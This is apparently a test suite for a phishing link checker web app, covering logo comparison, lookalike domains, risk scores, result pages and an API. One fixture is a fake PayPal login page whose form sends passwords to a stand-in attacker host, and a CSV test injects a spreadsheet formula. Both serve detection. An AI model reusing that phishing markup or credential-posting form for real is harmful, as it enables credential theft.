"""The one-step link check: brand and logo comparison, warning signs, score bands, page and API."""

import io
import os
import unittest
from datetime import datetime, timedelta, timezone
from unittest.mock import patch
from urllib.parse import urlsplit

from PIL import Image, ImageDraw

from helpers import post, prepare_client, sign_in

import app
import brands
import history
import link_check
import live_analysis
import whois_lookup

API_KEY = "test-key-0123456789abcdef"


def _icon(colour, shape):
    image = Image.new("RGBA", (32, 32), (255, 255, 255, 0))
    draw = ImageDraw.Draw(image)
    if shape == "circle":
        draw.ellipse((4, 4, 28, 28), fill=colour)
    else:
        draw.rectangle((2, 10, 30, 22), fill=colour)
        draw.polygon([(16, 2), (30, 30), (2, 30)], fill=(0, 0, 0, 255))
    buffer = io.BytesIO()
    image.save(buffer, "PNG")
    return buffer.getvalue()


PAYPAL_ICON = _icon((0, 48, 135, 255), "mark")
OTHER_ICON = _icon((220, 120, 0, 255), "circle")

PHISH = b"""<html><head><title>Log in to your PayPal account</title><link rel="icon" href="/favicon.png"></head>
<body><img src="/img/paypal-logo.png" alt="PayPal"><h1>Your account has been limited</h1>
<p>Verify your account within 24 hours or your account will be suspended.</p>
<form action="https://collect.evil-host.ru/p.php" method="post"><input name="email"><input type="password" name="pw">
<button>Log In</button></form><p>Copyright 2024 PayPal Inc.</p></body></html>"""
OFFICIAL = (b"""<html><head><title>PayPal: Pay, Send and Save Money</title><meta property="og:site_name" content="PayPal">
<link rel="icon" href="/favicon.ico"></head><body><img src="/logo.png" alt="PayPal logo"><h1>Pay, send and save</h1><p>"""
            + b"PayPal lets you pay online securely. " * 20
            + b"""</p><form action="/signin"><input name="email"><input type="password"></form>
<p>(c) 1999-2026 PayPal. All rights reserved.</p></body></html>""")
NEWS = (b"""<html><head><title>PayPal shares rise after earnings | Daily Markets</title>
<meta property="og:site_name" content="Daily Markets"></head><body><h1>PayPal shares rise</h1><p>"""
        + b"PayPal reported revenue. Analysts expect PayPal to grow. " * 5 + b"</p></body></html>")
RECIPE = (b"""<html><head><title>Apple pie recipe | Grandma's Kitchen</title><meta property="og:site_name" content="Grandma's Kitchen">
</head><body><h1>Classic apple pie</h1><p>""" + b"Slice the apples and bake for 45 minutes. " * 20 + b"</p></body></html>")
HOTLINK = b"""<html><head><title>Account verification</title>
<link rel="icon" href="https://www.paypalobjects.com/webstatic/icon/pp258.png"></head><body>
<img class="site-logo" src="https://www.paypalobjects.com/webstatic/mktg/logo/pp_cc_mark_111x69.jpg">
<form><input type="password"></form><p>Sign in to your PayPal account to continue.</p></body></html>"""
GOOGLE = (b"""<html><head><title>Google</title><link rel="icon" href="/favicon.ico"></head><body>
<img alt="Google" src="/images/branding/googlelogo/2x/googlelogo_color_272x92dp.png"><form action="/search">
<input name="q"></form><p>Google offered in English. (c) 2026 Google</p></body></html>""")
CARD_FORM = (b"""<html><head><title>Rewards</title></head><body><h1>Claim your reward</h1>
<form action="/pay"><input name="cardnumber" placeholder="Card number"><input name="cvv"></form></body></html>""")

SITES = {
    "paypal-secure-login.xyz": (PHISH, {"/favicon.png": PAYPAL_ICON}),
    "secure-account-check.web.app": (PHISH, {"/favicon.png": OTHER_ICON}),
    "www.paypal.com": (OFFICIAL, {"/favicon.ico": PAYPAL_ICON}),
    "dailymarkets.com": (NEWS, {"/favicon.ico": OTHER_ICON}),
    "grandmas-kitchen.com": (RECIPE, {}),
    "rewards-centre.example": (CARD_FORM, {}),
    "account-verify-center.com": (HOTLINK, {}),
    "www.google.com": (GOOGLE, {"/favicon.ico": OTHER_ICON}, "https://www.google.com.hk/"),
    "www.google.com.hk": (GOOGLE, {"/favicon.ico": OTHER_ICON}),
    "www.amazon.de": (b"<html><head><title>Amazon.de</title></head><body><img alt='Amazon logo' src='/logo.png'>"
                      b"<form><input type='password'></form><p>Amazon</p></body></html>", {}),
    "netflixtechblog.com": (b"<html><head><title>Netflix TechBlog</title><meta property='og:site_name' "
                            b"content='Netflix TechBlog'></head><body><h1>Engineering</h1></body></html>", {}),
}


def fake_fetch(url, max_bytes, deadline=None, same_origin_only=False):
    parts = urlsplit(url)
    if parts.hostname not in SITES:
        raise live_analysis.LiveAnalysisError("The website hostname could not be resolved.", 502)
    html, files = SITES[parts.hostname][:2]
    final = SITES[parts.hostname][2] if len(SITES[parts.hostname]) > 2 else None
    path = parts.path or "/"
    if final and path == "/":
        return fake_fetch(final, max_bytes, deadline, same_origin_only)
    if path in files:
        return live_analysis._FetchedResource(url, 200, "image/png", files[path], ["93.184.216.34"], tls_verified=True)
    if path.endswith((".png", ".ico", ".svg")):
        return live_analysis._FetchedResource(url, 404, "text/html", b"", ["93.184.216.34"], tls_verified=True)
    return live_analysis._FetchedResource(url, 200, "text/html; charset=utf-8", html, ["93.184.216.34"], tls_verified=True)


def check(url, whois=None):
    link_check._icon_cache.clear()
    with patch("live_analysis._fetch_resource", side_effect=fake_fetch), \
            patch("whois_lookup.lookup", side_effect=lambda domain: whois):
        return link_check.check_link(url)


def keys(result):
    return {item["key"] for item in result["signals"]}


class BrandCatalogueTests(unittest.TestCase):
    def test_lookalike_domains(self):
        for domain, brand in (("paypa1.com", "paypal"), ("arnazon.in", "amazon"), ("gooogle.com", "google"),
                              ("app1e.com", "apple"), ("hdfcbamk.com", "hdfc"), ("flipkarts.shop", "flipkart")):
            with self.subTest(domain=domain):
                self.assertEqual(brands.lookalike_of(domain)[0].key, brand)
        for domain in ("paypal.com", "finance.com", "apply.com", "example.com", "amazon.in", "github.com"):
            with self.subTest(domain=domain):
                self.assertIsNone(brands.lookalike_of(domain))

    def test_brand_names_in_text_need_whole_words_for_short_names(self):
        self.assertEqual([b.key for b in brands.brands_in_text("Log in to your PayPal account")], ["paypal"])
        self.assertEqual(brands.brands_in_text("subito and upside"), [])
        self.assertEqual([b.key for b in brands.brands_in_text("Bank of America | Online Banking")], ["bankofamerica"])

    def test_logo_comparison(self):
        self.assertTrue(link_check.compare_logos(PAYPAL_ICON, PAYPAL_ICON)["match"])
        different = link_check.compare_logos(PAYPAL_ICON, OTHER_ICON)
        self.assertFalse(different["match"])
        self.assertLess(different["similarity"], 80)
        self.assertIsNone(link_check.compare_logos(b"not an image", PAYPAL_ICON))


class LinkCheckTests(unittest.TestCase):
    def setUp(self):
        self.official_icon = patch("link_check._official_icon_bytes", return_value=PAYPAL_ICON)
        self.official_icon.start()

    def tearDown(self):
        self.official_icon.stop()

    def test_impersonating_page_with_copied_logo_is_phishing(self):
        result = check("https://paypal-secure-login.xyz/signin")
        self.assertEqual(result["level"], "high")
        self.assertEqual(result["label"], "Phishing")
        self.assertGreaterEqual(result["score"], 85)
        self.assertEqual(result["brand"]["key"], "paypal")
        self.assertFalse(result["brand"]["official"])
        self.assertTrue(result["logo_compare"]["match"])
        self.assertIn("PayPal", result["headline"])
        self.assertTrue({"impersonation", "logo_copied", "password_offsite", "brand_in_address"} <= keys(result))
        self.assertTrue(result["site"]["logo"].startswith("data:image/png;base64,"))

    def test_impersonation_on_free_hosting_without_copied_logo(self):
        result = check("https://secure-account-check.web.app/")
        self.assertEqual(result["level"], "high")
        self.assertIn("free_hosting", keys(result))
        self.assertFalse(result["logo_compare"]["match"])

    def test_official_site_looks_safe(self):
        result = check("https://www.paypal.com/signin")
        self.assertEqual(result["level"], "low")
        self.assertLessEqual(result["score"], 10)
        self.assertTrue(result["brand"]["official"])
        self.assertIsNone(result["logo_compare"])
        self.assertIn("official website", result["headline"])

    def test_country_site_redirect_is_official(self):
        # Seen live: Render's Singapore server is sent from google.com to google.com.hk.
        result = check("https://www.google.com/")
        self.assertEqual(result["domain"], "google.com.hk")
        self.assertEqual(result["level"], "low")
        self.assertTrue(result["brand"]["official"])
        self.assertFalse({"impersonation", "brand_in_address", "redirect_other", "thin_page"} & keys(result))

    def test_country_sites_of_global_brands_are_official(self):
        for domain, key in (("google.com.hk", "google"), ("amazon.de", "amazon"), ("apple.co.in", "apple"),
                            ("google.co.uk", "google"), ("paypal.fr", "paypal")):
            with self.subTest(domain=domain):
                self.assertEqual(brands.owner_of(domain).key, key)
        for domain in ("google.xyz", "google-login.com", "paypal.com.hk.evil.top", "sbi.co.uk", "hdfcbank.in"):
            with self.subTest(domain=domain):
                self.assertIsNone(brands.owner_of(domain))
        self.assertEqual(check("https://www.amazon.de/")["level"], "low")

    def test_brand_inside_a_longer_name_is_only_a_caution(self):
        result = check("https://netflixtechblog.com/")
        self.assertEqual(result["level"], "low")
        self.assertIn("brand_claim", keys(result))
        self.assertFalse({"brand_in_address", "impersonation"} & keys(result))
        self.assertIn("brand_in_address", keys(check("https://securenetflixlogin.top/")))

    def test_articles_and_recipes_do_not_claim_a_brand(self):
        for url in ("https://dailymarkets.com/paypal", "https://grandmas-kitchen.com/apple-pie"):
            with self.subTest(url=url):
                result = check(url)
                self.assertEqual(result["level"], "low")
                self.assertIsNone(result["brand"])
                self.assertNotIn("impersonation", keys(result))

    def test_logo_hotlinked_from_brand_servers_counts_as_a_claim(self):
        result = check("https://account-verify-center.com/")
        self.assertIn("impersonation", keys(result))
        self.assertEqual(result["level"], "high")
        self.assertIn("logo loaded from PayPal's servers", result["brand"]["evidence"])

    def test_brand_names_that_are_everyday_words(self):
        self.assertNotIn("brand_in_address", keys(check("https://sportsblogs.star-telegram.com/colleges/2011/x")))
        self.assertIn("brand_in_address", keys(check("https://telegram-login-verify.top/")))

    def test_brand_name_without_a_form_is_not_impersonation(self):
        self.assertNotIn("impersonation", keys(check("https://dailymarkets.com/paypal")))

    def test_card_form_on_unknown_site_is_flagged(self):
        self.assertIn("sensitive_form", keys(check("https://rewards-centre.example/")))

    def test_unreachable_lookalike_is_judged_from_the_address(self):
        result = check("https://paypa1-login.top/verify")
        self.assertFalse(result["fetched"])
        self.assertEqual(result["level"], "high")
        self.assertIn("lookalike", keys(result))
        self.assertIn("based on the link alone", result["advice"])

    def test_brand_in_address_with_scam_words(self):
        result = check("https://sbi-kyc-update.in/")
        self.assertEqual(result["level"], "high")
        self.assertTrue({"brand_in_address", "host_words"} <= keys(result))

    def test_address_only_warning_signs(self):
        self.assertIn("random_domain", keys(check("http://4169e1.com/q")))
        self.assertIn("email_in_link", keys(check("http://www.budgetbots.com/x/index.php?email=USER@DOMAIN.com")))
        self.assertIn("cms_folder", keys(check("http://vitahaus.com.br/wp-admin/css/blue/Dropbox/main.html")))
        self.assertIn("brand_in_path", keys(check("http://vitahaus.com.br/wp-admin/css/blue/Dropbox/main.html")))
        self.assertIn(check("http://192.168.0.1/login")["level"], ("elevated", "high"))

    def test_new_domain_raises_and_old_domain_lowers_the_score(self):
        now = datetime.now(timezone.utc)
        young = check("https://rewards-centre.example/", whois_lookup.WhoisResult(True, now - timedelta(days=5)))
        self.assertIn("new_domain", keys(young))
        old = check("https://dailymarkets.com/paypal", whois_lookup.WhoisResult(True, now - timedelta(days=3650)))
        self.assertEqual(old["site"]["domain_age_days"], 3650)
        self.assertTrue(any("10 years" in text for text in old["good_signs"]))

    def test_bad_input(self):
        for value in ("", "two words", "ftp://example.com/file"):
            with self.subTest(value=value):
                with self.assertRaises(link_check.LinkCheckError):
                    link_check.check_link(value)

    def test_summary_shape_for_history(self):
        summary = link_check.to_summary(check("https://paypal-secure-login.xyz/signin"))
        self.assertEqual(summary["overall_level"], "high")
        self.assertEqual(summary["overall_label"], "Phishing")
        self.assertIn("score", summary)
        self.assertEqual(summary["modules"][1]["title"], "Brand and logo comparison")


class LiveFindingsTests(unittest.TestCase):
    """Mistakes seen in the live 300-link test on the server."""

    def test_real_word_names_are_not_random(self):
        self.assertFalse(link_check._looks_random("adventisthealthsystem"))
        self.assertTrue(link_check._looks_random("tzsverjrzduo52siy"))
        self.assertTrue(link_check._looks_random("4169e1"))

    def test_broken_certificate_alone_is_not_phishing(self):
        def tls_error(url, max_bytes, deadline=None, same_origin_only=False):
            raise live_analysis.LiveAnalysisError("The website's security certificate could not be verified.", 502,
                                                  "tls_verify")
        with patch("live_analysis._fetch_resource", side_effect=tls_error), \
                patch("link_check._official_icon_bytes", return_value=None):
            result = link_check.check_link("https://owk-aqua.ru/")
        self.assertIn("tls", keys(result))
        self.assertNotEqual(result["level"], "high")

    def test_platform_age_is_not_the_page_age(self):
        old = whois_lookup.WhoisResult(True, datetime.now(timezone.utc) - timedelta(days=7000))
        result = check("https://secure-account-check.web.app/", old)
        self.assertIsNone(result["site"]["domain_age_days"])
        self.assertFalse(any("existed" in text for text in result["good_signs"]))


class AddressModelTests(unittest.TestCase):
    def test_model_ships_and_separates_obvious_cases(self):
        import address_model

        self.assertTrue(address_model.available())
        self.assertGreater(address_model.phishing_probability(
            "https://secure-verify-account-update.duckdns.org/paypal/webscr/login.php?cmd=_login"), 0.9)
        self.assertLess(address_model.phishing_probability("https://en.wikipedia.org/wiki/Phishing"), 0.3)

    def test_established_sites_are_not_scored_by_the_address_model(self):
        with patch("link_check._official_icon_bytes", return_value=None):
            for url in ("https://www.paypal.com/signin", "https://accounts.google.com/signin/v2/identifier",
                        "https://netbanking.hdfcbank.com/netbanking/", "https://www.udemy.com/join/login-popup/"):
                with self.subTest(url=url):
                    result = check(url)
                    self.assertNotIn("address_model", keys(result))
                    self.assertEqual(result["level"], "low")

    def test_hosting_platform_pages_are_not_trusted_as_popular(self):
        import brands

        self.assertTrue(brands.is_hosted_page("someone.github.io", "github.io"))
        self.assertFalse(brands.is_popular("someone.github.io", "github.io"))
        self.assertTrue(brands.is_popular("www.wikipedia.org", "wikipedia.org"))


class LinkCheckPageTests(unittest.TestCase):
    def setUp(self):
        history.clear()
        self.client = prepare_client(app.app)
        sign_in(self.client)
        self.official_icon = patch("link_check._official_icon_bytes", return_value=PAYPAL_ICON)
        self.official_icon.start()

    def tearDown(self):
        self.official_icon.stop()

    def post_check(self, url):
        link_check._icon_cache.clear()
        with patch("live_analysis._fetch_resource", side_effect=fake_fetch):
            return post(self.client, "/check", {"url": url})

    def test_home_is_the_link_box(self):
        page = self.client.get("/")
        self.assertEqual(page.status_code, 200)
        self.assertIn(b"Is this link safe?", page.data)
        self.assertIn(b'action="/check#result"', page.data)
        self.assertIn(b"Check a message", page.data)

    def test_phishing_result_page(self):
        response = self.post_check("https://paypal-secure-login.xyz/signin")
        self.assertEqual(response.status_code, 200)
        body = response.data
        for text in (b"score-card--high", b"Phishing", b"Website vs. the real brand", b"paypal.com",
                     b"Logo copied from PayPal", b"Why we flagged it", b"Report / PDF", b"Copy result"):
            self.assertIn(text, body)
        scan = history.search(kind="link")[0][0]
        self.assertEqual(scan["level"], "high")
        detail = self.client.get("/history/" + scan["id"])
        self.assertEqual(detail.status_code, 200)
        self.assertIn(b"Website vs. the real brand", detail.data)
        self.assertIn(b"Logo images are not kept in history", detail.data)
        report = self.client.get("/history/" + scan["id"] + "/report")
        self.assertIn(b"risk score", report.data)

    def test_safe_result_page(self):
        response = self.post_check("https://www.paypal.com/signin")
        self.assertIn(b"score-card--low", response.data)
        self.assertIn(b"Same website. This is the real PayPal.", response.data)

    def test_dashboard_tiles_recent_list_and_csv(self):
        empty = self.client.get("/").data
        self.assertIn(b"No checks yet", empty)
        self.assertNotIn(b"Try an example", empty)
        self.assertNotIn(b"Last 7 days", empty)
        self.post_check("https://paypal-secure-login.xyz/signin")
        self.post_check("https://www.paypal.com/signin")
        page = self.client.get("/").data
        self.assertIn(b"Last 7 days", page)
        self.assertIn(b'class="tile__value">2<', page)
        self.assertIn(b"score-pill--high", page)
        self.assertIn(b"score-pill--low", page)
        csv_response = self.client.get("/history.csv")
        self.assertEqual(csv_response.status_code, 200)
        self.assertEqual(csv_response.mimetype, "text/csv")
        lines = csv_response.data.decode().strip().splitlines()
        self.assertEqual(lines[0], "date_utc,type,checked,verdict,risk_score,level,user_feedback,source,id")
        self.assertEqual(len(lines), 3)
        self.assertIn("Phishing", csv_response.data.decode())

    def test_csv_neutralises_formulas(self):
        history.record("link", "web", {"url": "=HYPERLINK(\"http://x\")"}, {"overall_level": "low", "overall_label": "x", "score": 1})
        self.assertIn("'=HYPERLINK", self.client.get("/history.csv").data.decode())

    def test_url_parameter_prefills_the_box(self):
        page = self.client.get("/?url=https://www.paypal.com/signin").data
        self.assertIn(b'value="https://www.paypal.com/signin"', page)

    def test_logo_tool_hidden_without_tensorflow(self):
        nav = self.client.get("/").data.split(b"<nav", 1)[1].split(b"</nav>", 1)[0]
        self.assertNotIn(b"Logo image check", nav)

    def test_invalid_input_shows_error(self):
        response = post(self.client, "/check", {"url": "not a link at all"})
        self.assertEqual(response.status_code, 400)
        self.assertIn(b'aria-invalid="true"', response.data)

    def test_get_redirects_home(self):
        self.assertEqual(self.client.get("/check").status_code, 302)

    def test_message_page_offers_to_check_its_links(self):
        response = post(self.client, "/text-analysis", {"message": "Your parcel is on hold. Pay at www.indiapost-track.top/pay"})
        self.assertIn(b"Links in this message", response.data)
        self.assertIn(b'value="www.indiapost-track.top/pay"', response.data)
        self.assertIn(b"Check this link", response.data)


class LinkCheckAPITests(unittest.TestCase):
    def setUp(self):
        history.clear()
        self.client = app.app.test_client()
        app.app.config["RATE_LIMIT_ENABLED"] = False

    def test_check_endpoint(self):
        link_check._icon_cache.clear()
        with patch.dict(os.environ, {"PHISHING_API_KEYS": "tester:" + API_KEY}), \
                patch("live_analysis._fetch_resource", side_effect=fake_fetch), \
                patch("link_check._official_icon_bytes", return_value=PAYPAL_ICON):
            response = self.client.post("/api/v1/check", json={"url": "https://paypal-secure-login.xyz/signin"},
                                        headers={"X-API-Key": API_KEY})
            missing = self.client.post("/api/v1/check", json={}, headers={"X-API-Key": API_KEY})
        self.assertEqual(response.status_code, 200)
        body = response.get_json()
        self.assertEqual(body["verdict"], "Phishing")
        self.assertGreaterEqual(body["score"], 85)
        self.assertTrue(body["reasons"])
        self.assertNotIn("data:image", str(body))
        self.assertEqual(missing.status_code, 400)


if __name__ == "__main__":
    unittest.main()


class LiveEvaluationTests(unittest.TestCase):
    def test_summary_and_page(self):
        import live_eval

        records = [
            {"url": "a", "phishing": True, "level": "high", "fetched": True, "address_model": 0.99, "page_model": 0.2, "listed": True},
            {"url": "b", "phishing": True, "level": "low", "fetched": False, "address_model": 0.4, "listed": True},
            {"url": "c", "phishing": False, "level": "low", "fetched": True, "address_model": 0.1, "page_model": 0.1, "listed": False},
            {"url": "d", "phishing": False, "level": "invalid"},
        ]
        summary = live_eval.summarise(records)
        self.assertEqual(summary["checked"], 3)
        self.assertEqual(summary["all"]["phishing_caught"], 0.5)
        self.assertEqual(summary["with_known_bad_lists"]["phishing_caught"], 1.0)
        self.assertEqual(summary["address_model_auc"], 1.0)
        self.assertEqual(len(summary["mistakes"]), 1)
        self.assertEqual(len(live_eval._sample(100, 1)), 100)
        self.assertEqual(sum(1 for item in live_eval._sample(100, 1) if item["phishing"]), 50)

        client = prepare_client(app.app)
        sign_in(client)
        page = client.get("/evaluation")
        self.assertEqual(page.status_code, 200)
        self.assertIn(b"Accuracy test", page.data)
        self.assertEqual(post(client, "/evaluation", {"size": "7"}).status_code, 400)
        self.assertEqual(client.get("/healthz").get_json()["threat_feeds"]["enabled"], False)
